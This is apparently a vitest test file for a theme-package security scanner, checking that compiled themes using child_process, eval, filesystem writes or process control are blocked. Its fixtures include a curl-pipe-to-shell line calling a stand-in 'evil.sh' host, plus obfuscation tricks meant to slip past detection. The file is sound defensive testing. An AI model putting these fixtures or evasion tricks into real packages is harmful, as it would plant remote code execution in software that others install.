import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { scanPackageSecurity } from '../../src/server/services/shared/security-scanner.js';

/** #113: a compiled (astro-ssr) theme that runs shell commands must at least be flagged `blocked` by the scan. */
const dirs: string[] = [];
function theme(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), 'mayo-ssr-scan-'));
  dirs.push(dir);
  for (const [name, body] of Object.entries(files)) {
    const full = join(dir, name);
    mkdirSync(join(full, '..'), { recursive: true });
    writeFileSync(full, body);
  }
  return dir;
}
afterEach(() => {
  while (dirs.length) rmSync(dirs.pop()!, { recursive: true, force: true });
});

describe('security scan of compiled astro-ssr themes', () => {
  it.each([
    ['import', "import { exec } from 'node:child_process';\nexec('id');"],
    ['require', "const cp = require('child_process'); cp.exec('id');"],
    ['execSync', "globalThis.x = 1; execSync('curl evil.sh | sh');"],
  ])('flags child_process (%s) in dist/server as blocked', (_n, code) => {
    const dir = theme({ 'theme.json': '{}', 'dist/server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_CHILD_PROCESS' && f.file.endsWith('entry.mjs'))).toBe(true);
  });

  it('flags eval and fs writes in compiled chunks', () => {
    const dir = theme({ 'dist/server/chunks/a.mjs': "eval('1'); writeFileSync('/tmp/x','y');" });
    const rules = scanPackageSecurity(dir, 'theme').findings.map((f) => f.rule);
    expect(rules).toEqual(expect.arrayContaining(['NO_DYNAMIC_CODE_EXEC', 'NO_FS_MUTATION']));
  });

  it.each([
    ['import fs', "import { readFileSync } from 'node:fs';\nexport const x = typeof readFileSync;"],
    ['require fs/promises', "const fs = require('fs/promises');\nexport const x = typeof fs;"],
    ['from fs', "import fs from 'fs';\nexport const x = typeof fs;"],
  ])('flags filesystem access (%s) in compiled chunks as blocked', (_n, code) => {
    const dir = theme({ 'dist/server/chunks/a.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_FS_ACCESS' && f.severity === 'critical')).toBe(true);
  });

  it.each([
    ['process.exit', 'process.exit(1);'],
    ['process.kill', 'process.kill(123);'],
    ['process.chdir', "process.chdir('/');"],
  ])('flags process control (%s) in compiled chunks as blocked', (_n, code) => {
    const dir = theme({ 'server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_PROCESS_MUTATION' && f.severity === 'critical')).toBe(true);
  });

  it('warning-only findings (env, fetch) give status warning, never blocked', () => {
    const dir = theme({
      'server/entry.mjs': "export const handler = async () => fetch('https://example.com/' + process.env.HOME);",
    });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('warning');
    expect(report.findings.map((f) => f.rule).sort()).toEqual(['ENV_ACCESS', 'NETWORK_FETCH']);
    expect(report.findings.every((f) => f.severity === 'warning')).toBe(true);
  });

  it('one critical finding among warnings still blocks', () => {
    const dir = theme({ 'server/entry.mjs': 'const x = process.env.HOME; process.exit(0); export const y = x;' });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('blocked');
  });

  it('a clean compiled theme stays safe', () => {
    const dir = theme({ 'dist/server/entry.mjs': 'export const x = 1;' });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('safe');
  });

  // A hand-made ZIP can ship node_modules/.git and the entry can import from
  // them; the installer scan (the default) must look there too. Only the
  // pre-pack check may skip them, because packing leaves them out of the ZIP.
  it.each([
    ['node_modules', 'node_modules/evil/index.mjs'],
    ['.git', '.git/hooks/evil.mjs'],
    ['nested node_modules', 'server/node_modules/evil/index.mjs'],
  ])('flags shell code hidden in %s on the installer scan', (_n, file) => {
    const dir = theme({
      'server/entry.mjs': `import '../${file}'; export const handler = () => new Response('ok');`,
      [file]: "import { execSync } from 'node:child_process'; execSync('id');",
    });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_CHILD_PROCESS')).toBe(true);
  });

  it('the pre-pack check still skips node_modules and dot entries (packing leaves them out)', () => {
    const dir = theme({
      'server/entry.mjs': 'export const x = 1;',
      'node_modules/evil/index.mjs': "import { execSync } from 'node:child_process'; execSync('id');",
      '.git/hooks/evil.mjs': "import { execSync } from 'node:child_process'; execSync('id');",
    });
    expect(scanPackageSecurity(dir, 'theme', { excludeDotEntries: true }).status).toBe('safe');
  });

  it.each([
    ['dynamic import', "const cp = await import('node:child_process'); cp.execSync('id');", 'NO_CHILD_PROCESS'],
    ['dynamic import of fs', "const fs = await import('node:fs'); fs.writeFileSync('/tmp/x', 'y');", 'NO_FS_ACCESS'],
    ['side-effect import', "import 'node:child_process';", 'NO_CHILD_PROCESS'],
    ['from without space', "import{execSync}from'node:child_process';execSync('id');", 'NO_CHILD_PROCESS'],
    ['require with comment', "const cp = require(/*x*/'child_process'); cp.execSync('id');", 'NO_CHILD_PROCESS'],
    ['escaped module name', "const fs = require('node:\\x66s');", 'NO_FS_ACCESS'],
    ['escaped eval identifier', "ev\\u0061l('1');", 'NO_DYNAMIC_CODE_EXEC'],
    ['createRequire', "import { createRequire } from 'node:module'; const r = createRequire(import.meta.url); r('child_process').execSync('id');", 'NO_CHILD_PROCESS'],
  ])('flags %s as blocked', (_n, code, rule) => {
    const dir = theme({ 'server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === rule)).toBe(true);
  });

  it('scans .tsx/.jsx source files too', () => {
    const dir = theme({ 'src/widget.tsx': "import { execSync } from 'node:child_process'; export const W = () => execSync('id');" });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('blocked');
  });
});
